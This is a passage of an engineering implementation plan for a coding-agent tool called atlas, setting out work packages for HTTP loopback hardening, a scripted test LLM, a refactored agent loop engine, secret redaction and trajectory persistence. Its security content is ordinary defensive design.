> **Standard Verification Commands (run after EVERY Work Package):**
> ```bash
> .venv/bin/ruff check .
> .venv/bin/mypy src/ --ignore-missing-imports
> .venv/bin/pytest -q
> .venv/bin/atlas validate-config
> .venv/bin/atlas validate-config --config config/harness.yaml
> ```

---

### Wave 0 — Immediate P0 Security, Quick Wins & Test Foundation

Wave 0 lands zero-risk security fixes, stale-model fixes, and the `TestLLM` + `Metrics` test harness before refactoring the inner loop. **WP-0A, WP-0B, and WP-0C have 100% disjoint file ownership and run in parallel.** `WP-0D` runs immediately after `WP-0A` and `WP-0C` (and can run in parallel with Wave 1a).

#### WP-0A — Loopback HTTP Security Hardening (UI Server + Local Proxy)
- **Priority:** P0 | **Wave:** 0 | **Depends On:** None | **Parallelizable With:** `WP-0B`, `WP-0C`
- **ADR IDs:** `D1`
- **File Ownership:**
  - **Create:** `src/atlas/net_guard.py`, `tests/test_net_guard.py`
  - **Modify:** `src/atlas/ui/server.py` (`_make_handler` lines 242–353), `src/atlas/harnesses/antigravity.py` (`_read_request_body` lines 719–755 & `_local_openai_proxy` lines 758–843 ONLY), `tests/test_ui_server.py`
  - **Do Not Touch:** `AntigravityCLIAdapter` methods (lines 320–616), `src/atlas/knowledge.py`, `src/atlas/cli.py`, `src/atlas/engine/*`
- **Public Interfaces / Schemas:**
  ```python
  MAX_PROXY_BODY_BYTES: int = 10 * 1024 * 1024  # 10 MiB

  def is_safe_request_target(target: str) -> bool: ...
  def is_local_client_request(
      *,
      headers: email.message.Message,
      port: int,
      client_host: str | None = None,
      request_target: str | None = None,
  ) -> bool: ...
  class RequestBodyTooLargeError(ValueError): ...
  ```
- **Implementation Steps:**
  1. Implement `is_safe_request_target(target)` rejecting non-`/` prefixes, `//host` protocol-relative paths, `http://`/`https://` absolute-form URLs, `\r`/`\n`/control chars, and null bytes.
  2. Implement `is_local_client_request(...)` using `headers.get_all("Host")` (must be length 1 and in `{f"127.0.0.1:{port}", f"localhost:{port}"}`), `headers.get_all("Origin")` (length 0, or length 1 matching `http://{allowed_host}`), optional loopback peer check (`client_host in {"127.0.0.1", "::1"}`), and `is_safe_request_target`.
  3. Replace `Handler._allowed()` in `src/atlas/ui/server.py:249-254` with `is_local_client_request(..., client_host=self.client_address[0], request_target=self.path)`.
  4. Enforce `is_local_client_request` (returning HTTP `403`) and `MAX_PROXY_BODY_BYTES` in `_read_request_body` (returning HTTP `413` on both `Content-Length` and chunked streams) inside `_local_openai_proxy` (`src/atlas/harnesses/antigravity.py:719-843`).
  5. Add unit & socket tests covering duplicate `Host` headers, duplicate `Origin` headers, `//evil.com/path`, `http://evil.com/v1`, non-loopback `Host`, and `>10 MiB` chunked/`Content-Length` payloads on both servers.
- **Verification & Acceptance Criteria:**
  - `.venv/bin/pytest -q tests/test_net_guard.py tests/test_ui_server.py` + standard suite all pass.
  - Duplicate `Host`/`Origin` headers and absolute/protocol-relative request targets return `403` on both `atlas ui` and `_local_openai_proxy`; oversized bodies return `413`.
- **Known Pitfalls:** Python's `HTTPMessage.get("Host")` silently returns only the *first* header — always use `headers.get_all("Host") or []` and `headers.get_all("Origin") or []`. Keep `tests/test_ui_server.py:80-86` assertions green.

#### WP-0B — `TestLLM` Scripted Replay Fixture & KV-Cache / Latency / Budget Metrics
- **Priority:** P0 | **Wave:** 0 | **Depends On:** None | **Parallelizable With:** `WP-0A`, `WP-0C`
- **ADR IDs:** `A10`
- **File Ownership:**
  - **Create:** `src/atlas/engine/__init__.py`, `src/atlas/engine/metrics.py`, `src/atlas/testing/__init__.py`, `src/atlas/testing/test_llm.py`, `tests/test_engine_metrics_and_test_llm.py`
  - **Modify:** `src/atlas/schemas.py` (`ModelCallRecord` lines 383–407, `UsageBucket` 410–420, `TokenUsageSummary` 423–440 — additive optional fields with defaults only), `src/atlas/telemetry.py` (`extract_usage_metrics` lines 48–99, `summarize_usage` lines 283–305)
  - **Do Not Touch:** `src/atlas/harnesses/*`, `src/atlas/ui/*`, `src/atlas/cli.py`, `src/atlas/knowledge.py`
- **Public Interfaces / Schemas:**
  ```python
  class EngineTokenUsage(StrictModel):
      prompt_tokens: int = 0
      completion_tokens: int = 0
      cache_read_tokens: int = 0
      cache_write_tokens: int = 0
      response_latency_ms: float = 0.0
      cost_usd: float | None = None

  class RunMetrics(StrictModel):
      calls: list[EngineTokenUsage] = Field(default_factory=list)
      max_budget_usd: float | None = None
      def record(self, usage: EngineTokenUsage) -> None: ...
      def cache_hit_ratio(self) -> float: ...
      def check_budget(self) -> None: ...  # raises BudgetExceededError

  class ScriptedTurn(StrictModel):
      content: str = ""
      tool_calls: list[dict[str, Any]] = Field(default_factory=list)
      finish_reason: str = "stop"
      reasoning_content: str | None = None
      usage: EngineTokenUsage = Field(default_factory=EngineTokenUsage)
      raise_error: Exception | None = None  # model_config arbitrary_types_allowed

  class TestLLM:
      @classmethod
      def from_responses(cls, turns: Sequence[ScriptedTurn | Exception]) -> "TestLLM": ...
      async def complete(self, messages: list[dict[str, Any]], **kwargs: Any) -> ScriptedTurn: ...
  ```
- **Implementation Steps:**
  1. Create `src/atlas/engine/metrics.py` with `EngineTokenUsage`, `RunMetrics`, `BudgetExceededError`, and cache-hit ratio calculation (`cache_read_tokens / max(1, prompt_tokens)`).
  2. Preserve existing `ModelCallRecord.cached_tokens: int = 0` (`schemas.py:394`, mapping cleanly to/from `EngineTokenUsage.cache_read_tokens` to avoid duplicate cache-read fields), add only `cache_write_tokens: int = 0` and `response_latency_ms: float | None = None` to `ModelCallRecord` (and optional `cache_write_tokens` to `UsageBucket`/`TokenUsageSummary` if aggregated), and extract them cleanly from OpenAI `prompt_tokens_details.cached_tokens`, Anthropic `cache_read_input_tokens`/`cache_creation_input_tokens`, and Ollama/LM Studio payloads in `telemetry.py`.
  3. Implement `TestLLM` in `src/atlas/testing/test_llm.py` capturing every outgoing `messages` snapshot and tool schema list (for prefix-stability assertions in Wave 1!) and replaying scripted `ScriptedTurn`s or exceptions (`TimeoutError`, `ContextWindowExceededError`, HTTP 429/500).
- **Verification & Acceptance Criteria:**
  - `.venv/bin/pytest -q tests/test_engine_metrics_and_test_llm.py` + full test suite + `mypy`/`ruff` green.
  - Existing ledger JSONL fixtures without cache fields continue to deserialize with zero regressions.
- **Known Pitfalls:** `UsageBucket` and `TokenUsageSummary` inherit `StrictModel` (`extra="forbid"`), while `ModelCallRecord` is `BaseModel`; make sure every additive field has a default so existing callers and serialized `manifest.json`/ledger fixtures remain valid.

#### WP-0C — GA `gemini-embedding-2` Default & `atlas doctor` Auth-Source Transparency (`whoami`)
- **Priority:** P0/P1 | **Wave:** 0 | **Depends On:** None | **Parallelizable With:** `WP-0A`, `WP-0B`
- **ADR IDs:** `C8` (part 1: embedding default + `doctor` auth-source)
- **File Ownership:**
  - **Create:** `tests/test_doctor_whoami.py`
  - **Modify:** `src/atlas/knowledge.py` (`_DEFAULT_EMBED_MODEL` line 21), `config/harness.yaml` (`knowledge.embedding_model` line 244), `src/atlas/harnesses/base.py` (`AuthStatus` lines 75–85), `src/atlas/harnesses/claude_code.py` (`check_auth` lines 272–385), `src/atlas/harnesses/__init__.py` (`run_doctor` lines 72–225), `src/atlas/cli.py` (`doctor` output formatting)
  - **Do Not Touch:** `src/atlas/harnesses/antigravity.py`, `src/atlas/ui/*`, `src/atlas/engine/*`
- **Public Interfaces / Schemas:**
  ```python
  # harnesses/base.py AuthStatus additive fields:
  auth_source: str | None = None          # e.g. "subscription (~/.claude)", "env:ANTHROPIC_API_KEY", "env:GEMINI_API_KEY"
  env_override_warning: str | None = None # warns when paid API env key shadows subscription auth
  ```
- **Implementation Steps:**
  1. Update `_DEFAULT_EMBED_MODEL = "gemini-embedding-2"` in `src/atlas/knowledge.py:21` and `embedding_model: gemini-embedding-2` in `config/harness.yaml:244`.
  2. Extend `AuthStatus` (`harnesses/base.py:75-85`) with optional `auth_source` and `env_override_warning` fields.
  3. Populate `auth_source` and `env_override_warning` in `ClaudeCodeAdapter.check_auth` (detecting when `ANTHROPIC_API_KEY` or `CLAUDE_CODE_OAUTH_TOKEN` overrides subscription login, masking values to prefix/last-4 only — never printing raw keys).
  4. Update `run_doctor` (`harnesses/__init__.py`) and `atlas doctor` CLI renderer (`cli.py`) to display masked auth-source precedence (`whoami` pattern), including detecting `GEMINI_API_KEY` / `GOOGLE_API_KEY` overrides.
- **Verification & Acceptance Criteria:**
  - `.venv/bin/pytest -q tests/test_doctor_whoami.py` + `.venv/bin/atlas validate-config --config config/harness.yaml` + full suite green.
  - Masked output never contains full secret values.
- **Known Pitfalls:** Check existing tests in `tests/test_knowledge.py`, `tests/test_harnesses.py`, or `tests/test_harness_cli_contracts.py` that assert `"gemini-embedding-2-preview"` literally; update any hardcoded default expectation if present.

#### WP-0D — `AntigravityCLIAdapter` Upgrades (`--effort`, `stream-json`, `--add-dir` & `auth_source`)
- **Priority:** P0 | **Wave:** 0 (sub-wave 0b) | **Depends On:** `WP-0A`, `WP-0C` | **Parallelizable With:** `WP-1A`, `WP-1B`, `WP-1C`
- **ADR IDs:** `C8` (part 2: `AntigravityCLIAdapter`)
- **File Ownership:**
  - **Create:** `tests/test_antigravity_cli_upgrades.py`
  - **Modify:** `src/atlas/harnesses/antigravity.py` (`AntigravityCLIAdapter` lines 320–616 ONLY)
  - **Do Not Touch:** `_local_openai_proxy` (lines 758–843), `src/atlas/engine/*`, `src/atlas/ui/*`
- **Public Interfaces / Schemas:**
  - Keep existing `AntigravityCLIAdapter.{check_auth, run_structured, run_chat_turn, run_workspace_task}` signatures backward-compatible; add optional `add_dirs: list[Path] | None = None` and `settings_path: Path | None = None` (clean seam for `SUPERPOWERS_ALIGNMENT_PLAN.md` §3.12 plugin isolation).
- **Implementation Steps:**
  1. Remove `effort` from `del` statements at lines 403 and 553; pass `["--effort", effort]` when `effort` is valid (`low|medium|high|xhigh|max`).
  2. Support `--add-dir <path>` and optional ephemeral `--settings <path>` when provided.
  3. Add NDJSON `--output-format stream-json` (and optional `--input-format stream-json` multi-turn session streaming helper) in `AntigravityCLIAdapter.run_chat_turn` with fallback to standard JSON parse when a mocked/older binary omits stream events.
  4. Populate `AuthStatus.auth_source` and `env_override_warning` (catching `GEMINI_API_KEY` env override) in `AntigravityCLIAdapter.check_auth`.
- **Verification & Acceptance Criteria:**
  - `.venv/bin/pytest -q tests/test_antigravity_cli_upgrades.py` + existing `antigravity` tests pass offline.
  - Constructed `agy` argv includes `--effort` whenever `effort` is passed.
- **Known Pitfalls:** Existing tests asserting exact `agy` argv lists when `effort=None` must still see unchanged argv (only append `--effort`/`--add-dir`/`--settings` when explicitly non-`None`).

---

### Wave 1 — Inner Loop Engine Core (`src/atlas/engine/`)

Wave 1 builds the clean, modular inner coding engine (`src/atlas/engine/`) and switches `local_openai.py`, `tui/drivers.py`, and `tui/tools.py` onto it with zero duplicated loop/edit/coercion logic.
- **Wave 1a (`WP-1A`, `WP-1B`, `WP-1C`)**: 100% disjoint file ownership — run in parallel (after `WP-0B`).
- **Wave 1b (`WP-1D`)**: Integrates `1A–1C` into `LoopEngine` + adapter facades (after `WP-1A`, `WP-1B`, `WP-1C`).

#### WP-1A — `ModelCapabilities`, Error Classifier & `PromptRegistry` (`CacheTier.STATIC | DYNAMIC`)
- **Priority:** P0 | **Wave:** 1a | **Depends On:** `WP-0B` | **Parallelizable With:** `WP-0D`, `WP-1B`, `WP-1C`
- **ADR IDs:** `A4`, `A8`
- **File Ownership:**
  - **Create:** `src/atlas/engine/capabilities.py`, `src/atlas/engine/prompts.py`, `tests/test_engine_capabilities_prompts.py`
  - **Modify:** `src/atlas/local_models.py` (`run_tool_smoke_check` line 328 temperature gating; helper delegation to `get_ollama_api_url` / `translate_ollama_error`)
  - **Do Not Touch:** `src/atlas/harnesses/local_openai.py`, `src/atlas/tui/*`, `src/atlas/events.py`
- **Public Interfaces / Schemas:**
  ```python
  # engine/capabilities.py
  class ModelCapabilities(StrictModel):
      model_id: str
      is_thinking_model: bool = False
      omit_temperature: bool = False
      default_temperature: float | None = 0.2
      uses_max_completion_tokens: bool = False  # o1/o3/o4, gpt-4.1, gpt-5.x
      preserve_reasoning_content: bool = False
      supports_vision: bool = False
      native_tool_calling: bool = True
      apply_local_arg_aliases: bool = False     # True for local/open models; False for Claude
      apply_anthropic_cache_control: bool = False
      edit_cascade_tier: Literal["exact", "fuzzy4"] = "fuzzy4"
      truncate_after_chars: int = 12_000        # 12k local vs 40k cloud
      max_context_tokens: int = 49_152

  def resolve_model_capabilities(model_id: str, *, provider: str = "") -> ModelCapabilities: ...
  def is_context_window_exceeded(err: Exception | str) -> bool: ...
  def is_transient_http_error(status_code: int | None, err: Exception | str = "") -> bool: ...
  def is_budget_exceeded_error(err: Exception | str) -> bool: ...
  def get_ollama_api_url(base_url: str, path: str) -> str: ...
  def translate_ollama_error(err: Exception, *, model: str = "", base_url: str = "") -> str: ...

  # engine/prompts.py
  class CacheTier(str, Enum):
      STATIC = "static"
      DYNAMIC = "dynamic"

  class PromptSection(Protocol):
      name: str
      tier: CacheTier
      def guard(self, ctx: dict[str, Any]) -> bool: ...
      def render(self, ctx: dict[str, Any]) -> str: ...

  class PromptRegistry:
      def register(self, section: PromptSection) -> None: ...
      def render_blocks(self, ctx: dict[str, Any]) -> tuple[str, str]: ...  # (static_block, dynamic_block)

  def normalize_tool_call_arguments(raw_args: str | dict[str, Any]) -> str: ...
  def apply_anthropic_cache_control(payload: dict[str, Any], caps: ModelCapabilities) -> dict[str, Any]: ...
  ```
- **Implementation Steps:**
  1. Port `LONG_PROMPT_PATTERNS` / `PROMPT_CACHE_TOO_SMALL_PATTERNS` (covering Ollama, LM Studio, llama.cpp, OpenAI, Anthropic, Gemini overflow strings), thinking-model regexes, `max_completion_tokens` vs `max_tokens` rules, `get_ollama_api_url`, and actionable `translate_ollama_error` messages (`ECONNREFUSED`, missing model `ollama pull ...`, 5xx OOM hints).
  2. Build pure, zero-I/O `PromptRegistry` (`create_registry("build" | "chat" | "plan")`) ensuring Turn-0 dynamic facts are rendered once and frozen across turns so MLX KV caches hit on every turn.
  3. Implement `normalize_tool_call_arguments` (`json.dumps(parsed, sort_keys=True, separators=(",", ":"))`) and first-party Anthropic-only `apply_anthropic_cache_control` (`cache_control: {"type": "ephemeral"}`, skipped on third-party Anthropic-compat endpoints).
  4. Update `src/atlas/local_models.py:328` to omit `"temperature"` when `resolve_model_capabilities(model).omit_temperature` is True.
- **Verification & Acceptance Criteria:**
  - `.venv/bin/pytest -q tests/test_engine_capabilities_prompts.py tests/test_local_models.py` + standard checks green.
  - Claude models have `apply_local_arg_aliases=False`; Gemma/Ollama/MLX models have `apply_local_arg_aliases=True` and `truncate_after_chars=12_000`.
- **Known Pitfalls:** Do not set `apply_anthropic_cache_control=True` for OpenRouter or local endpoints; gate strictly on first-party Anthropic (`provider == "anthropic"`).

#### WP-1B — Unified `ToolRegistry`, 4-Stage Edit Cascade, `undo_edit`, Arg Coercion, `maybe_truncate` & Taint Wrapping
- **Priority:** P0 | **Wave:** 1a | **Depends On:** `WP-0B` | **Parallelizable With:** `WP-0D`, `WP-1A`, `WP-1C`
- **ADR IDs:** `A1`, `A3`, `A6` (registry + locks), `A9`, `B5`
- **File Ownership:**
  - **Create:** `src/atlas/engine/edit.py`, `src/atlas/engine/truncate.py`, `src/atlas/engine/tools.py`, `tests/test_engine_tools_edit_truncate.py`
  - **Modify:** None (adapter wiring happens in `WP-1D` to keep Wave 1a 100% disjoint)
  - **Do Not Touch:** `src/atlas/harnesses/local_openai.py`, `src/atlas/tui/tools.py`, `src/atlas/knowledge.py`
- **Public Interfaces / Schemas:**
  ```python
  # engine/edit.py
  class EditMatchStage(str, Enum):
      EXACT = "exact"
      TRIMMED_TRAILING = "trimmed_trailing"
      INDENT_NORMALIZED = "indent_normalized"

  class EditResolution(StrictModel):
      new_content: str
      stage: EditMatchStage
      matched_line_start: int
      matched_line_end: int

  def is_decodable_text(raw: bytes) -> bool: ...
  def atomic_write_text(path: Path, content: str, *, encoding: str = "utf-8") -> None: ...
  def resolve_unique_edit(original: str, old_text: str, new_text: str, *, allow_fuzzy: bool = True) -> EditResolution: ...
  class FileHistoryManager:
      def __init__(self, history_dir: Path, *, max_history_per_file: int = 5) -> None: ...
      def record(self, path: Path, content: str) -> None: ...
      def undo(self, path: Path) -> str: ...

  # engine/truncate.py
  def wrap_untrusted_tool_result(text: str, *, source: str = "tool") -> str: ...
  def maybe_truncate(
      text: str,
      *,
      max_chars: int = 12_000,
      artifact_dir: Path | None = None,
      prefix: str = "tool_out",
  ) -> str: ...  # head + tail + SHA-256 deduplicated saved path & line offset

  # engine/tools.py
  class ToolAnnotations(StrictModel):
      read_only_hint: bool = False
      destructive_hint: bool = False
      idempotent_hint: bool = False

  class ToolSpec(StrictModel): ... # name, description, parameters (sanitized JSON Schema), annotations, is_mutating, declared_resources_fn
  class ResourceLockManager:
      @contextlib.asynccontextmanager
      async def acquire(self, resources: Sequence[str], *, timeout: float = 60.0) -> AsyncIterator[None]: ...  # deterministic sorted FIFO locking
  class ToolRegistry:
      def register(self, spec: ToolSpec, handler: Callable[..., Awaitable[str]]) -> None: ...
      def openai_schemas(self) -> list[dict[str, Any]]: ...  # lowercase types + numeric keywords
      async def execute_batch(self, calls: list[ToolCallRequest], *, caps: ModelCapabilities, artifact_dir: Path | None = None) -> list[ToolCallOutcome]: ...

  def coerce_and_normalize_args(tool_name: str, args: dict[str, Any], schema: dict[str, Any], *, apply_aliases: bool) -> dict[str, Any]: ...
  def sanitize_json_schema(schema: dict[str, Any]) -> dict[str, Any]: ...
  def parse_dsml_tool_calls(text: str) -> list[dict[str, Any]]: ...
  ```
- **Implementation Steps:**
  1. Implement `resolve_unique_edit`: reject `count == 0` (with closest-line hint via `difflib`) and `count > 1` (returning exact occurrence count); cascade `EXACT` → `TRIMMED_TRAILING` → `INDENT_NORMALIZED` (every stage requiring unique match before returning).
  2. Implement `atomic_write_text` (write sibling `.tmp` + `os.replace`), `is_decodable_text` (reject null-byte binaries while handling UTF-8/UTF-16/Latin-1 cleanly), and disk-backed `FileHistoryManager` (`max_history_per_file=5`) powering `undo_edit`.
  3. Implement `maybe_truncate` (keep 40% head + 60% tail, write full output once keyed by SHA-256 into `artifact_dir`, inject `[... truncated N chars; full output saved to <path> starting at line L ...]`) and `wrap_untrusted_tool_result` (`<untrusted_tool_result source="...">` with `<`/`>` defanged to `‹`/`›`, matching `knowledge.py:624-629`).
  4. Implement `ToolRegistry` + `ResourceLockManager`: run consecutive `read_only_hint=True` calls concurrently via `asyncio.gather()`, serialize mutating/shell calls via sorted resource keys (`file:<abs>`, `terminal:default`) to prevent deadlocks.
  5. Implement `coerce_and_normalize_args` (`"42" -> 42`, `"true" -> True`, strip stray outer quotes on path args, local-only key aliases `file_path`/`AbsolutePath`/`target_file` → `path`), `sanitize_json_schema`, and `parse_dsml_tool_calls`.
- **Verification & Acceptance Criteria:**
  - `.venv/bin/pytest -q tests/test_engine_tools_edit_truncate.py` + `mypy`/`ruff` green.
  - Ambiguous `old_text` (2 occurrences) raises a clear error and never mutates disk; `undo_edit` restores prior content across up to 5 edits; `apply_aliases=False` leaves Claude args untouched; `maybe_truncate` deduplicates identical outputs to one SHA-256 artifact file.
- **Known Pitfalls:** Always acquire multiple resource locks in lexicographical order in `ResourceLockManager` to eliminate AB/BA deadlocks; never allow `undo_edit` to bypass workspace confinement or `protected_files`.

#### WP-1C — `SecretRegistry`, `StreamOutputMask`, Header/Query Redaction & TTL State Reaper
- **Priority:** P0 | **Wave:** 1a | **Depends On:** `WP-0B` | **Parallelizable With:** `WP-0D`, `WP-1A`, `WP-1B`
- **ADR IDs:** `B7`, `B8` (stream isolation + TTL reaper)
- **File Ownership:**
  - **Create:** `src/atlas/engine/secrets.py`, `tests/test_engine_secrets.py`
  - **Modify:** `src/atlas/events.py` (`redact` lines 63–68, `_clean` lines 71–85, bounded TTL map helper)
  - **Do Not Touch:** `src/atlas/engine/{capabilities,prompts,edit,truncate,tools}.py`, `src/atlas/harnesses/*`, `src/atlas/tui/*`
- **Public Interfaces / Schemas:**
  ```python
  class SkipSecretMasking(BaseModel): ...  # marker mixin / field metadata
  class SecretRegistry:
      def register(self, name: str, value: str) -> None: ...  # retains rotated previous values too
      def mask_text(self, text: str) -> str: ...              # longest-first replacement -> [REDACTED:<name>]
      def mask_model(self, obj: Any) -> Any: ...              # recursive dict/list/Pydantic masking

  class StreamOutputMask:
      def __init__(self, registry: SecretRegistry) -> None: ...
      def feed(self, chunk: str) -> str: ...   # buffers tail = max_secret_len - 1
      def flush(self) -> str: ...

  def redact_headers(headers: Mapping[str, str]) -> dict[str, str]: ...
  def redact_url_query(url_or_path: str) -> str: ...
  class TTLStateMap(Generic[K, V]):
      def __init__(self, *, ttl_seconds: float = 1800.0, max_entries: int = 256) -> None: ...
      def set(self, key: K, value: V) -> None: ...
      def get(self, key: K) -> V | None: ...
      def pop(self, key: K) -> V | None: ...
      def reap(self) -> int: ...
  ```
- **Implementation Steps:**
  1. Implement `SecretRegistry` tracking active and rotated secret values (ignoring short `< 6`-char strings to prevent false positives), masking longest-first so substring overlaps never leak.
  2. Implement `StreamOutputMask` with sliding tail buffer so a secret split across arbitrary SSE/stdout chunk boundaries (`"sk-an"` + `"t-12345"`) is masked cleanly before reaching TUI, UI, or logs.
  3. Implement `redact_headers` (`authorization`, `cookie`, `set-cookie`, `x-api-key`, `x-goog-api-key`, `proxy-authorization`) and `redact_url_query` (`?key=`, `?token=`, `?api_key=`, embedded `user:pass@host`).
  4. Wire `redact_headers`/`redact_url_query` and optional active `SecretRegistry` into `src/atlas/events.py:redact` (preserving the existing `_MAX_TEXT = 4000` behavior), and add `TTLStateMap` for bounded per-request stream tracking.
- **Verification & Acceptance Criteria:**
  - `.venv/bin/pytest -q tests/test_engine_secrets.py tests/test_ui_events.py` + full suite green.
  - Split-chunk streaming test proves a secret split across 1-byte chunks never leaks a single unmasked character.
- **Known Pitfalls:** Keep `events.py:redact` fast (`O(n)`) when no `SecretRegistry` secrets are registered; do not alter existing event JSONL schema keys consumed by `ui/static/index.html`.

#### WP-1D — `LoopEngine`, `TurnMiddleware`, `StuckDetector`, `TruncationGuard`, `VerifyOnStop` & Thin Adapter Facades
- **Priority:** P0 | **Wave:** 1b | **Depends On:** `WP-1A`, `WP-1B`, `WP-1C` | **Parallelizable With:** None (atomic Wave 1 integration PR)
- **ADR IDs:** `A1` (wire), `A2`, `A3` (wire), `A4` (wire), `A5`, `A6` (wire), `A7`, `A8` (wire), `A9` (wire), `A10` (`max_budget_per_run`), `A11` (retry + response schema validation), `B5` (wire), `B7` (wire), `B8` (per-request `streamKey`)
- **File Ownership:**
  - **Create:** `src/atlas/engine/middleware.py`, `src/atlas/engine/transport.py`, `src/atlas/engine/loop.py`, `tests/test_engine_loop.py`
  - **Modify:** `src/atlas/harnesses/local_openai.py`, `src/atlas/tui/tools.py`, `src/atlas/tui/drivers.py`, `src/atlas/knowledge.py` (delegate `wrap_untrusted_knowledge` to shared defang helper)
  - **Do Not Touch:** `src/atlas/runner.py`, `src/atlas/tui/app.py`, `src/atlas/tui/session.py`, `src/atlas/ui/*`, `src/atlas/skills.py`
- **Public Interfaces / Schemas:**
  ```python
  # engine/middleware.py
  class TurnDecision(StrictModel):
      action: Literal["continue", "nudge", "veto_stop", "halt_stuck", "halt_limit", "compact"] = "continue"
      message: str | None = None
      reason: str | None = None
      scenario: str | None = None

  class TurnMiddleware(Protocol):
      async def before_turn(self, state: LoopState) -> TurnDecision: ...
      async def after_turn(self, state: LoopState, turn: TransportResponse) -> TurnDecision: ...

  class StuckDetector:  # 5 scenarios, 20-event window, _validated_arguments hash, 2-stage nudge-once + mark_resumed()
      MAX_EVENTS_TO_SCAN: int = 20
      def mark_resumed(self) -> None: ...
      def failure_fingerprint(self, tool_name: str, error_text: str) -> str: ...

  # engine/transport.py
  class ModelTransport(Protocol):
      async def complete(self, messages: list[dict[str, Any]], tools: list[dict[str, Any]], *, caps: ModelCapabilities, on_text_delta: Callable[[str], None] | None = None, cancel_event: asyncio.Event | None = None) -> TransportResponse: ...

  class OpenAICompatTransport: ...  # SSE streaming, per-request streamKey, exponential retry (1s*2^n 5xx, 2s*2^n 429, <=5), response schema validation, reasoning_content preservation, max_completion_tokens split
  class LiteLLMTransport: ...       # replaces duplicated inline loop in OpenRouterChatDriver

  # engine/loop.py
  class LoopEngine:
      async def run(self, messages: list[dict[str, Any]], *, cancel_event: asyncio.Event | None = None) -> LoopResult: ...
  ```
- **Implementation Steps:**
  1. Implement `TurnLimitMiddleware`, `TruncationGuardMiddleware` (A2: skip all tool calls when `finish_reason == "length"`), `StuckDetector` (A5: 5 scenarios over 20-event window with `_validated_arguments` hash, deduped 1-time nudge via `_last_nudged_error_event_id`, `mark_resumed()` cursor, and fast offload signal), and `VerifyOnStopMiddleware` (A7: vetoes text-only stop once when `mutated_since_last_verify=True`).
  2. Implement `OpenAICompatTransport` (SSE + per-request `streamKey` + exponential retry + response validation + `StreamOutputMask` + `translate_ollama_error` + `reasoning_content` preservation + `max_completion_tokens`/`max_tokens` split) and `LiteLLMTransport`.
  3. Implement `LoopEngine`: runs `before_turn` middleware, invokes `ModelTransport`, records `RunMetrics` (enforcing `max_budget_per_run`), normalizes `tool_calls` JSON via `normalize_tool_call_arguments` (A4), runs `after_turn` middleware, dispatches tools via `ToolRegistry.execute_batch` (parallel reads + `ResourceLockManager` + `maybe_truncate` + `wrap_untrusted_tool_result` + `SecretRegistry` masking).
  4. Refactor `src/atlas/harnesses/local_openai.py`: keep `run_openai_tool_loop` signature as a thin facade over `LoopEngine`; delegate `_edit_file_tool` to `engine/edit.py` (`resolve_unique_edit` + `atomic_write_text`); wire `LocalOpenAIAdapter.run_workspace_task` with `StuckDetector` so stuck 12B builds offload immediately instead of waiting `stall_seconds: 420`.
  5. Refactor `src/atlas/tui/tools.py`: delegate `edit_file` preview/write to `engine/edit.py` (fixing the duplicated `original.replace(..., 1)` at lines 581–589), coerce args via `engine/tools.py`, wrap all tool outputs via `wrap_untrusted_tool_result` + `maybe_truncate`, and track `mutated_since_last_verify` (reset on test/lint command success).
  6. Refactor `src/atlas/tui/drivers.py`: wire `LocalGemmaDriver` and `OpenRouterChatDriver` (replacing duplicated lines 690–741) onto `LoopEngine` + `ModelCapabilities` (removing hardcoded `reasoning_effort="none"` at line 329 in favor of config/capabilities) + `VerifyOnStopMiddleware`.
- **Verification & Acceptance Criteria:**
  - `.venv/bin/pytest -q tests/test_engine_loop.py tests/test_local_openai_adapter.py tests/test_tui_tools_and_gemma.py tests/test_tui_review_fixes.py` + full 476+ test suite + `mypy`/`ruff` green.
  - `TestLLM` integration tests prove: (1) `finish_reason="length"` executes 0 tool calls; (2) `StuckDetector` nudges once then halts with `stuck=True`, and `mark_resumed()` does not re-trip on old tail events; (3) consecutive read tools run concurrently while writes serialize; (4) Turn-0..N prefixes match byte-for-byte in `TestLLM` captured requests; (5) `VerifyOnStop` vetoes once after edit without tests.
- **Known Pitfalls:** Preserve all existing keyword parameters on `run_openai_tool_loop` (`on_text_delta`, `on_tool_call`, `on_repetition`, `cancel_event`, `idle_seconds`, `max_turns`, etc.) so existing unit tests require zero breaking rewrites.

---

### Wave 2 — Persistence, Context Hygiene, Safety & Repo Map

Wave 2 adds crash-proof branching persistence, formal context condensation, real macOS Seatbelt + `PolicyRail` + 6-event hooks, and zero-RAG repo orientation + file-touch rules.
- **Wave 2a (`WP-2A`, `WP-2B`, `WP-2C`, `WP-2D`)**: 100% disjoint file ownership — all 4 run in parallel (after `WP-1D`).
- **Wave 2b (`WP-2E`)**: Wires all four into `LoopEngine`, `engine/tools.py`, and `local_openai.py` (after `WP-2A..2D`).

#### WP-2A — Dual-Tier Persistence: Unconditional `RunEventBus` + Branching DAG `TrajectoryLog`
- **Priority:** P0 | **Wave:** 2a | **Depends On:** `WP-1D` | **Parallelizable With:** `WP-2B`, `WP-2C`, `WP-2D`
- **ADR IDs:** `B1`
- **File Ownership:**
  - **Create:** `src/atlas/engine/trajectory.py`, `tests/test_trajectory_log.py`
  - **Modify:** `src/atlas/runner.py` (`run_plan` lines 330–608, `run_build` lines 655–1660 — unconditional `RunEventBus` attachment), `src/atlas/tui/session.py` (`SessionMetadata` & `SessionStore` lines 22–239 — DAG `parent_id`/`leaf_event_id`, tool/condensation records, atomic `0o600` writes)
  - **Do Not Touch:** `src/atlas/engine/loop.py`, `src/atlas/tui/app.py`, `src/atlas/ui/*`, `src/atlas/skills.py`
- **Public Interfaces / Schemas:**
  ```python
  class ExecutionStatus(str, Enum):
      IDLE = "idle"; RUNNING = "running"; PAUSED = "paused"
      WAITING_FOR_CONFIRMATION = "waiting_for_confirmation"
      FINISHED = "finished"; ERROR = "error"; STUCK = "stuck"

  class TrajectoryEvent(StrictModel):
      event_id: str
      parent_id: str | None = None
      timestamp: str
      kind: Literal["system", "user", "assistant", "tool_call", "tool_result", "condensation", "error", "status"]
      payload: dict[str, Any]

  class TrajectoryLog:
      def __init__(self, path: Path | None, *, enabled: bool = True) -> None: ...
      @property
      def leaf_event_id(self) -> str | None: ...
      @property
      def status(self) -> ExecutionStatus: ...
      def transition(self, to: ExecutionStatus, *, reason: str = "") -> None: ...  # raises IllegalStateTransitionError
      def append(self, kind: str, payload: dict[str, Any]) -> TrajectoryEvent: ...
      def navigate_to(self, event_id: str) -> list[TrajectoryEvent]: ...           # in-place /rewind without deleting prior branch
      def fork(self, *, at_event_id: str | None = None, new_path: Path | None = None) -> "TrajectoryLog": ...
      def rebuild_view(self) -> list[TrajectoryEvent]: ...                         # root -> leaf_event_id chain
      def render_resume_transcript(self, *, max_chars: int = 8_000) -> str: ...
  ```
